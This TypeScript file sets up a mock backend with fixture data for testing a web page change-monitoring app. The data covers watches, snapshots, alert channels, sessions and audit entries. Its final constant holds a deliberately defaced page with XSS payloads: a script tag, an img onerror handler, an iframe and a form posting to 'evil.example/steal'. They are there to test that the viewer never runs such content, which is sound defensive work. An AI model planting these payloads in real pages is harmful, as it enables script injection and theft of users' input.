import type {
  AiStatusInfo,
  ApiToken,
  AuditEntry,
  Channel,
  ChangeDetail,
  Delivery,
  ImportReport,
  Member,
  PruneReport,
  RetentionOverrides,
  RetentionPolicy,
  SessionInfo,
  SessionState,
  Tag,
  Workspace,
  Snapshot,
  Watch,
} from "../api/types";
import { resetPassword } from "./credentials";
import {
  DEFAULT_RETENTION_POLICY,
  makeAiStatus,
  makeChange,
  makeChannel,
  makeDelivery,
  makeSnapshot,
  makeTag,
  makeWatch,
} from "./fixtures";

/** In-memory backend state for MSW handlers. Reset after every test. */
export interface Db {
  watches: Watch[];
  changes: ChangeDetail[];
  snapshots: Snapshot[];
  /** Snapshot id to stored body text. */
  bodies: Record<string, string>;
  checks: string[];
  channels: Channel[];
  /** Watch id to mapped channel ids. */
  watchChannels: Record<string, string[]>;
  deliveries: Delivery[];
  /** Every channel secret the API was sent, to prove it is never echoed. */
  secrets: string[];
  tags: Tag[];
  /** Watch id to mapped tag ids. */
  watchTags: Record<string, string[]>;
  aiStatus: AiStatusInfo;
  retentionDefaults: RetentionPolicy;
  retentionOverrides: RetentionOverrides;
  lastPrune: PruneReport | null;
  databaseBytes: number | null;
  importJobs: ImportReport[];
  session: SessionState;
  tokens: ApiToken[];
  members: Member[];
  sessions: SessionInfo[];
  /** CSRF tokens sent on unsafe requests, in order. */
  csrfSeen: (string | null)[];
  /** Workspaces the signed-in user belongs to. */
  workspaces: Workspace[];
  /** Audit log entries returned by `GET /api/v1/audit`. */
  auditEntries: AuditEntry[];
  /** Valid single-use password reset token in MSW tests. */
  resetToken: string | null;
}

export { MOCK_PASSWORD } from "./credentials";

export const CSRF = "csrf-test-token";

/** Signed in as the owner of the default workspace. */
export function ownerSession(overrides: Partial<SessionState> = {}): SessionState {
  return {
    authenticated: true,
    auth_mode: "password",
    setup_required: false,
    password_reset_enabled: false,
    oidc_enabled: false,
    oidc_provider_name: null,
    user: { id: "u-owner", email: "owner@example.com", display_name: "Olive Owner" },
    workspace: { id: "00000000-0000-0000-0000-000000000001", name: "Default" },
    role: "owner",
    csrf_token: CSRF,
    ...overrides,
  };
}

export function signedOut(
  setupRequired = false,
  overrides: Partial<SessionState> = {},
): SessionState {
  return {
    authenticated: false,
    auth_mode: "password",
    setup_required: setupRequired,
    password_reset_enabled: false,
    oidc_enabled: false,
    oidc_provider_name: null,
    user: null,
    workspace: null,
    role: null,
    csrf_token: null,
    ...overrides,
  };
}

function empty(): Db {
  return {
    watches: [],
    changes: [],
    snapshots: [],
    bodies: {},
    checks: [],
    channels: [],
    watchChannels: {},
    deliveries: [],
    secrets: [],
    tags: [],
    watchTags: {},
    aiStatus: makeAiStatus(),
    retentionDefaults: { ...DEFAULT_RETENTION_POLICY },
    retentionOverrides: {
      days: null,
      snapshots: null,
      errors_days: null,
      deliveries_days: null,
      audit_days: null,
    },
    lastPrune: null,
    databaseBytes: 8_705_715,
    importJobs: [],
    session: ownerSession(),
    tokens: [],
    members: [
      {
        user_id: "u-owner",
        email: "owner@example.com",
        display_name: "Olive Owner",
        role: "owner",
        joined_at: "2026-12-01T10:00:00Z",
      },
    ],
    sessions: [
      {
        id: "s-1",
        ip: "203.0.113.5",
        user_agent: "Firefox on Linux",
        created_at: "2026-12-01T10:00:00Z",
        last_seen_at: "2026-12-11T10:00:00Z",
        expires_at: "2026-12-18T10:00:00Z",
        current: true,
      },
    ],
    csrfSeen: [],
    workspaces: [{ id: "00000000-0000-0000-0000-000000000001", name: "Default", role: "owner" }],
    auditEntries: [
      {
        id: "aud-1",
        workspace_id: "00000000-0000-0000-0000-000000000001",
        actor_id: "u-owner",
        actor_email: "owner@example.com",
        action: "auth.login",
        target_type: "user",
        target_id: "u-owner",
        ip: "203.0.113.5",
        details: { method: "password" },
        created_at: "2026-12-11T10:00:00Z",
      },
      {
        id: "aud-2",
        workspace_id: "00000000-0000-0000-0000-000000000001",
        actor_id: "u-owner",
        actor_email: "owner@example.com",
        action: "watch.deleted",
        target_type: "watch",
        target_id: "11111111-1111-4111-8111-111111111111",
        ip: "203.0.113.5",
        details: { name: "Old watch" },
        created_at: "2026-12-10T09:00:00Z",
      },
    ],
    resetToken: "valid-reset-token-1234567890",
  };
}

export const db: Db = empty();

export function resetDb() {
  Object.assign(db, empty());
  resetPassword();
}

/** A small realistic dataset used by most screen tests. */
export function seedDefault() {
  const t1 = makeTag();
  const t2 = makeTag({
    id: "ttttttt2-tttt-4ttt-8ttt-ttttttttttt2",
    name: "Staging",
    colour: "#1D4ED8",
    watch_count: 1,
  });
  db.tags = [t1, t2];

  const w1 = makeWatch({
    tags: [{ id: t1.id, name: t1.name, colour: t1.colour }],
  });
  const w2 = makeWatch({
    id: "44444444-4444-4444-8444-444444444444",
    name: "",
    url: "https://status.example.org/very/long/path/that/should/wrap/on/narrow/screens?x=1",
    consecutive_failures: 3,
    last_error: "connection refused",
    tags: [{ id: t2.id, name: t2.name, colour: t2.colour }],
  });
  const w3 = makeWatch({
    id: "55555555-5555-4555-8555-555555555555",
    name: "Paused blog",
    url: "https://blog.example.net/",
    enabled: false,
    last_checked_at: null,
    last_changed_at: null,
    tags: [],
  });
  db.watches = [w1, w2, w3];
  db.watchTags = { [w1.id]: [t1.id], [w2.id]: [t2.id], [w3.id]: [] };

  db.changes = [
    makeChange(),
    makeChange({
      id: "66666666-6666-4666-8666-666666666666",
      created_at: "2026-12-09T08:00:00Z",
      severity: "none",
      signals: [],
      reviewed_at: "2026-12-09T09:00:00Z",
      diff: "@@ -1 +1 @@\n-a\n+b\n",
    }),
    makeChange({
      id: "77777777-7777-4777-8777-777777777777",
      watch_id: w2.id,
      created_at: "2026-12-08T08:00:00Z",
      severity: "low",
    }),
  ];
  db.snapshots = [
    makeSnapshot(),
    makeSnapshot({
      id: SNAP_AFTER,
      fetched_at: "2026-12-10T08:00:00Z",
      status_code: 200,
      content_hash: "def456",
      error: null,
    }),
    makeSnapshot({
      id: SNAP_BEFORE,
      fetched_at: "2026-12-10T07:55:00Z",
      status_code: 200,
      content_hash: "aaa111",
      error: null,
    }),
    makeSnapshot({
      id: "88888888-8888-4888-8888-888888888888",
      fetched_at: "2026-12-11T09:50:00Z",
      status_code: 503,
      content_hash: null,
      error: "HTTP 503 Service Unavailable",
    }),
  ];
  const ch1 = makeChannel();
  const ch2 = makeChannel({
    id: "aaaaaaa2-aaaa-4aaa-8aaa-aaaaaaaaaaa2",
    name: "Paused webhook",
    config: { url: "https://hooks.example.net/lookout" },
    enabled: false,
    min_severity: "high",
  });
  db.channels = [ch1, ch2];
  db.watchChannels = { [w1.id]: [ch1.id] };
  db.deliveries = [
    makeDelivery(),
    makeDelivery({
      id: "ddddddd2-dddd-4ddd-8ddd-ddddddddddd2",
      channel_id: ch2.id,
      channel_name: ch2.name,
      status: "dead",
      attempts: 6,
      last_status_code: 500,
      last_error: "receiver returned HTTP 500",
      sent_at: null,
    }),
  ];
  db.bodies = {
    [SNAP_BEFORE]: "<h1>Welcome</h1>\n<p>Footer</p>\n",
    [SNAP_AFTER]: HOSTILE_BODY,
  };
  return { w1, w2, w3, ch1, ch2, t1, t2 };
}

export const SNAP_BEFORE = "99999999-9999-4999-8999-999999999991";
export const SNAP_AFTER = "99999999-9999-4999-8999-999999999992";

/** A defaced snapshot with script, iframe and a form: must never run or submit. */
export const HOSTILE_BODY = [
  "<h1>Hacked by nobody</h1>",
  "<script>window.__pwned = 1; parent.__pwned = 1;</script>",
  '<iframe src="https://evil.example/frame"></iframe>',
  '<form action="https://evil.example/steal"><input name="p"><button>Go</button></form>',
  '<img src=x onerror="parent.__pwned=1">',
  "",
].join("\n");
